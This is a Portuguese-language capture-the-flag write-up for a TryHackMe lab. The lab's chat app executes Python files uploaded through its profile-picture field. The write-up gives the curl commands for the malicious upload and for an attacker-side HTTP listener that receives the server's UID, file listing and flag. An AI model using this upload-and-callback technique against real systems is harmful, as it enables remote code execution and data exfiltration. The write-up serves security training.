# Speed Chatting

Na sala [Speed Chatting](https://tryhackme.com/room/lafb2026e4), o aplicativo Speed Chatter oferece um campo para trocar a foto de perfil. Ele aceita um arquivo `.py` nesse campo e o executa no servidor. Um pequeno script pode informar o usuário do processo e ler a flag no diretório da aplicação.

Use a Kali local conectada à VPN do TryHackMe. Inicie a **Lab Machine** e use seu IP na porta `5000`.

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -i "http://$TARGET:5000/"
```

## 1. Localizar o upload

Inspecione o HTML da página principal. A troca de avatar faz `POST /upload_profile_pic` com o campo multipart `profile_pic`.

```bash
curl -s "http://$TARGET:5000/" |
  grep -E '<title>|<form|name=.profile_pic'
```

O cabeçalho HTTP identifica um servidor Python/Werkzeug. O formulário de foto é a entrada que testaremos. Para confirmar execução e obter a flag sem manter um shell reverso, usaremos um script de diagnóstico que envia o resultado por HTTP para a Kali.

## 2. Preparar receptor e payload

Descubra o IP da sua interface VPN. Se a VPN estiver configurada na Kali, inicie o receptor em um terminal próprio, limitado a esse IP e a uma pasta vazia:

```bash
ip route get "$TARGET"
export VPN_IP='IP_DA_INTERFACE_VPN'
mkdir -p /tmp/speed-callback
python3 -m http.server 8000 --bind "$VPN_IP" --directory /tmp/speed-callback
```

Se a Kali usa a VPN do **Windows**, execute o [receptor de callback](scripts/receive_callback.ps1) num PowerShell do Windows, dentro da pasta `series/love-at-first-breach-2026` do repositório:

```powershell
$env:VPN_IP = 'IP_DA_VPN_DO_WINDOWS'
.\scripts\receive_callback.ps1 -BindIP $env:VPN_IP -Port 8000
```

Na Kali, defina `export VPN_IP='IP_DA_VPN_DO_WINDOWS'` para o payload apontar ao mesmo endereço. O receptor imprime a URL recebida e decodificada; encerre-o com `Ctrl+C` após a leitura.

Em outro terminal da Kali, entre na pasta `series/love-at-first-breach-2026` e copie o [script de diagnóstico que usamos](scripts/speed_chatting_probe.py) para um arquivo temporário, substituindo `VPN_IP` pelo endereço encontrado:

```bash
cd series/love-at-first-breach-2026
sed "s/VPN_IP/$VPN_IP/" scripts/speed_chatting_probe.py > /tmp/speed_probe.py
python3 -m py_compile /tmp/speed_probe.py
```

O script consulta o UID, lista os arquivos no diretório atual e, se existir, lê `flag.txt`. Esses dados são enviados como parâmetros de uma requisição GET ao receptor.

## 3. Enviar o arquivo no campo de foto

Faça o upload mantendo a extensão `.py`:

```bash
curl -i -s -F 'profile_pic=@/tmp/speed_probe.py' \
  "http://$TARGET:5000/upload_profile_pic"
```

No terminal do receptor, procure uma linha `GET /?...`. Na instância testada, ela mostrou `uid=0`, `cwd=/opt/Speed_Chat` e `flag=THM{...}`. Isso confirma que o código enviado foi executado como root e leu a flag da própria VM. Decodifique o valor de `flag` da URL, envie-o à sala e encerre o receptor com `Ctrl+C`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the flag? | `THM{R3v...}` |

## Arquivos auxiliares

- [speed_chatting_probe.py](scripts/speed_chatting_probe.py) - Testa as requisições da aplicação de mensagens.
- [receive_callback.ps1](scripts/receive_callback.ps1) - Recebe o callback pelo IP VPN do Windows quando a Kali depende da conexão do host.
